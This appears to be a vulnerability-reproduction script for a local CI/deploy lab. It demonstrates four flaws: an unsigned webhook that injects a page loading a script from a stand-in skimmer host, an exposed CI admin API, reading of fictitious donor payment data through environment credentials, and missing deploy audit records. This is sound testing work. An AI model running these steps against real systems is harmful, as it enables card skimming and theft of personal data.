#!/usr/bin/env bash
# main（脆弱構成）で4つの構造上の弱点を再現する。127.0.0.1 の自分のラボにだけ実行すること。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24020}"
CI_PORT="${LAB_CI_PORT:-24021}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-ci-deploy-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] else 1)' "$SERVICE_ID" 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_audit="$(docker compose exec -T cidb psql -U postgres -d lab_ci -t -A -c "SELECT count(*) FROM ci_deploy_audit;")"
case "$pre_audit" in
  ''|*[!0-9]*) echo "ERROR: could not read ci_deploy_audit count (got '${pre_audit}')" >&2; exit 1 ;;
esac

echo "=== [1] Unsigned deploy through the public entrance replaces the campaign page ==="
MARKER="lab-skim-$(date +%s)-$$"
python3 - "$BASE_URL" "$MARKER" "$TMP_DIR/deploy.json" <<'PY'
import json, pathlib, sys, urllib.error, urllib.request

base, marker, out = sys.argv[1:4]
page = (
    "<!doctype html><html lang=\"ja\"><head><meta charset=\"utf-8\"><title>campaign</title></head><body>"
    f"<h1>冬の寄付キャンペーン</h1><!-- {marker} -->"
    f"<script src=\"https://skimmer.example.invalid/collect.js?m={marker}\"></script>"
    "</body></html>"
)
body = json.dumps({
    "repository": "lab/campaign-site",
    "ref": "refs/heads/main",
    "site": "campaign",
    "files": {"index.html": page},
}).encode()
# 署名ヘッダー（X-Lab-Signature-256）を付けずに送る
req = urllib.request.Request(f"{base}/ci/hooks/deploy", data=body, method="POST",
                             headers={"Content-Type": "application/json"})
try:
    with urllib.request.urlopen(req, timeout=10) as r:
        status, text = r.status, r.read().decode("utf-8", "replace")
except urllib.error.HTTPError as e:
    status, text = e.code, e.read().decode("utf-8", "replace")
if status != 200:
    sys.exit(f"FAIL: expected unsigned deploy via public gateway to be accepted (200), got {status}: {text[:200]}")
d = json.loads(text)
if d.get("status") != "deployed" or d.get("site") != "campaign":
    sys.exit(f"FAIL: unexpected deploy response {d}")
pathlib.Path(out).write_text(text, encoding="utf-8")
print(f"unsigned deploy accepted: job_id={d.get('job_id')}")
PY

campaign_html="$(curl -fsS -m 5 "${BASE_URL}/campaign/")"
case "$campaign_html" in
  *"skimmer.example.invalid/collect.js?m=${MARKER}"*) ;;
  *) echo "FAIL: campaign page was not replaced by the unsigned deploy" >&2; exit 1 ;;
esac
echo "REPRODUCED [1]: an unsigned webhook replaced /campaign/ with a page loading an external script (marker ${MARKER})."

echo "=== [2] CI admin API is reachable from the public entrance and a host port ==="
curl -fsS -m 5 "${BASE_URL}/ci/api/jobs" > "$TMP_DIR/jobs_gw.json"
curl -fsS -m 5 "http://127.0.0.1:${CI_PORT}/api/jobs" > "$TMP_DIR/jobs_direct.json"
curl -fsS -m 5 "http://127.0.0.1:${CI_PORT}/ready" > "$TMP_DIR/ready_direct.json"
python3 - "$TMP_DIR/deploy.json" "$TMP_DIR/jobs_gw.json" "$TMP_DIR/jobs_direct.json" "$TMP_DIR/ready_direct.json" "$SERVICE_ID" <<'PY'
import json, pathlib, sys

dep, gw, direct, rdy = (json.loads(pathlib.Path(p).read_text(encoding="utf-8")) for p in sys.argv[1:5])
service_id = sys.argv[5]
if rdy.get("service") != service_id:
    sys.exit(f"FAIL: direct CI port is not {service_id}: {rdy}")
for label, obj in (("gateway /ci/api/jobs", gw), ("direct /api/jobs", direct)):
    ids = [j.get("job_id") for j in obj.get("jobs", [])]
    if dep["job_id"] not in ids:
        sys.exit(f"FAIL: {label} did not list job {dep['job_id']}: {ids[:5]}")
print(f"REPRODUCED [2]: job {dep['job_id']} is listed by the CI admin API via gateway /ci/ and direct port.")
PY

echo "=== [3] Code running on the CI host can read the payment DB with credentials in its environment ==="
pay_out="$(docker compose exec -T ci python3 - <<'PY'
import json, os, sys
import psycopg

url = os.environ.get("PAYMENT_DATABASE_URL", "")
if not url:
    sys.exit("FAIL: PAYMENT_DATABASE_URL is not present in the CI environment")
with psycopg.connect(url, connect_timeout=3) as conn:
    rows = conn.execute("SELECT donor_name, phone, card_last4 FROM donor_payments ORDER BY payment_id").fetchall()
print(json.dumps({"rows": len(rows), "first_name": rows[0][0] if rows else None, "first_phone": rows[0][1] if rows else None}, ensure_ascii=False))
PY
)"
python3 - "$pay_out" <<'PY'
import json, sys
d = json.loads(sys.argv[1].strip().splitlines()[-1])
if d.get("rows") != 3 or d.get("first_name") != "山田 太郎" or d.get("first_phone") != "090-0000-0011":
    sys.exit(f"FAIL: expected to read 3 fictitious donor rows from the CI container, got {d}")
print(f"REPRODUCED [3]: from inside the CI container, donor_payments returned {d['rows']} rows (first: {d['first_name']}).")
PY

echo "=== [4] Deploy requests leave no audit record ==="
post_audit="$(docker compose exec -T cidb psql -U postgres -d lab_ci -t -A -c "SELECT count(*) FROM ci_deploy_audit;")"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected no new ci_deploy_audit rows on vulnerable main (pre=${pre_audit}, post=${post_audit})" >&2
  exit 1
fi
echo "REPRODUCED [4]: ci_deploy_audit stayed at ${post_audit} rows after an unsigned deploy."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
